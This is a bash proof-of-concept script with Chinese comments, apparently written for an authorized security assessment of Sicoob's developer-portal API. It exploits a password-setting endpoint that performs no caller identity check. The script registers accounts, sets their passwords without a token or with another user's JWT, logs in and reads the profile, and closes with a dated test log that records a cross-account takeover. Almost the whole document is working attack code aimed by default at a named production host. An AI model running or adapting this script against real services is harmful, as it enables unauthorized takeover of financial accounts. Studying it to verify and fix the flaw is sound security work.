#!/usr/bin/env bash
# Sicoob 开发者门户 v2 /autenticacoes/senhas —— 「初次设密」接口无调用者身份校验
# 用法: ./sicoob_portal_developers_autenticacoes_senhas_reset.sh
# 说明: 仅用 sec-test 假数据；改动真实账号前需客户书面授权。
# 定级提示: 只有 isSenhaCadastrada=false 的账号可被设密；已设密账号一律 400（见 step 6）。
set -u
HOST="${1:-https://api.sicoob.com.br}"
P="$HOST/portal-developers/v2"
CID="portal_developer_web"          # 硬编码于 developers.sicoob.com.br 公开 bundle
CURL="curl -sk --noproxy '*' -m 30"

CPF="${CPF:-68595700168}"           # 需通过 mod-11 校验位的合法 CPF
EMAIL="${EMAIL:-sec-test@example.com}"
SENHA="${SENHA:-Xx123456!}"

echo "=== 0) 对照：无 client_id 的设密请求（预期被网关拒） ==="
$CURL -o /dev/null -w '%{http_code} %{size_download}\n' -X PUT "$P/autenticacoes/senhas" \
  -H 'Content-Type: application/json' -d '{}'

echo "=== 1) 匿名建号，取 _id + hashCadastroSenha + isSenhaCadastrada ==="
REG=$($CURL -X POST "$P/usuarios" -H "client_id: $CID" -H 'Content-Type: application/json' \
  -d "{\"cpf\":\"$CPF\",\"tipo\":\"FISICA\",\"telefone\":\"11999990000\",\"email\":\"$EMAIL\",\"nome\":\"SEC TEST\"}")
echo "$REG"
ID=$(printf '%s' "$REG" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("_id",""))' 2>/dev/null)
HASH=$(printf '%s' "$REG" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("hashCadastroSenha",""))' 2>/dev/null)
STATE=$(printf '%s' "$REG" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("isSenhaCadastrada",""))' 2>/dev/null)
[ -z "$ID" ] && { echo "[!] 未取到 _id，检查 client_id 或接口是否已加固"; exit 1; }
echo "id=$ID hash=$HASH isSenhaCadastrada=$STATE"
[ "$STATE" = "False" ] || [ "$STATE" = "false" ] || echo "[!] 该账号已设密，后续 PUT 预期 400（这正是状态门）"

echo "=== 2) 零调用者身份设密（无 JWT / 无 Cookie） ==="
$CURL -w '\n[%{http_code} %{size_download}]\n' -X PUT "$P/autenticacoes/senhas" \
  -H "client_id: $CID" -H 'Content-Type: application/json' \
  -d "{\"id\":\"$ID\",\"hashCadastroSenha\":\"$HASH\",\"email\":\"$EMAIL\",\"cpf\":\"$CPF\",\"senha\":\"$SENHA\"}"
# 期望: 200 {"mensagem":"O cadastro da senha foi realizado com sucesso."}

echo "=== 3) 用新口令登录取 JWT ==="
LOGIN=$($CURL -X POST "$P/autenticacoes/logins" -H "client_id: $CID" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$EMAIL\",\"senha\":\"$SENHA\"}")
echo "$LOGIN"
TOK=$(printf '%s' "$LOGIN" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("token",""))' 2>/dev/null)
[ -z "$TOK" ] && { echo "[!] 登录未取到 token → 设密可能未生效"; exit 1; }
echo "${TOK%.*}.<sig>"   # 打印头部+payload，不输出完整签名
printf '%s' "$TOK" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null; echo

echo "=== 4) 用 JWT 访问受保护路由（证明 JWT 是真授权层） ==="
$CURL -o /dev/null -w 'with-token    %{http_code} %{size_download}\n' "$P/escopos" \
  -H "client_id: $CID" -H "x-sicoob-portal-developers: $TOK"
$CURL -w 'without-token %{http_code} %{size_download}\n' "$P/escopos" -H "client_id: $CID"
# 期望: with-token 200；without-token 401 {"error":"JsonWebTokenError"}

echo "=== 5) 读当前账号档案（闭环） ==="
$CURL -w '\n[%{http_code} %{size_download}]\n' "$P/usuarios" \
  -H "client_id: $CID" -H "x-sicoob-portal-developers: $TOK"

echo "=== 6) 判决性对照 ==="
# 6a) 调用者身份被完全忽略：对全新未设密账号分别用 <无头> / <garbage JWT> / <他人 JWT> 设密，
#     三次都应 200 且随后都能登录。此对照证明接口没有「调用者 == 目标」概念。
# 6b) 状态门（必做）：对已 isSenhaCadastrada=true 的账号、四项全对、带本人 JWT 重放 step 2
#     → 预期 400 {"error":"Não foi possível encontrar o usuário com as informações especificadas"}
#     追加 "isSenhaCadastrada":false 仍 400；原口令登录仍 200 → 已设密账号不可重置。
# 6c) 参数门：错误 hash（随机 UUID / 他人 hash）→ 400；id/hash 正确但 email/cpf 属他人 → 400。

# ---------------------------------------------------------------------------
# 【实测记录 2026-11-14 03:36-03:56 UTC | finding#1465】
# 自建 A(id=6af7d75473eec0ad1170fb54) / B(id=6af7d75873eec0ad1170fb5a) 及 C/D/E/F/G 共 7 个 sec-test 账号：
#   - 无 JWT / garbage JWT / A 的 JWT 三种调用者对全新账号设密 → 均 200，均可用新口令登录(200)
#   - A 的 JWT + B 的 id/hash/email/cpf 给 B 设密 → 200；B 邮箱+新口令登录 → 200 拿到 B 的 JWT；
#     GET /usuarios(带 B 的 JWT) → 200，回 B 的 _id/email、isSenhaCadastrada=true（跨账号接管闭环）
#   - 已设密的 G（四项全对 + tokenG，另发追加 isSenhaCadastrada:false）→ 两发均 400，原口令仍可登录
#     （同现象在 A 自设密后、B 设密后以 no-JWT/garbage-JWT/tokenA 重复出现，共 6 次一致）
#   - 结论：本接口 = 未设密账号的「初次设密」零身份校验，非任意账号改密 → medium。
# 原始产物: /opt/artex/data/tasks/35/i53846/{verify.py,verify_result.json,round2.py,round2_result.json,r_c1..r_g4}
# ---------------------------------------------------------------------------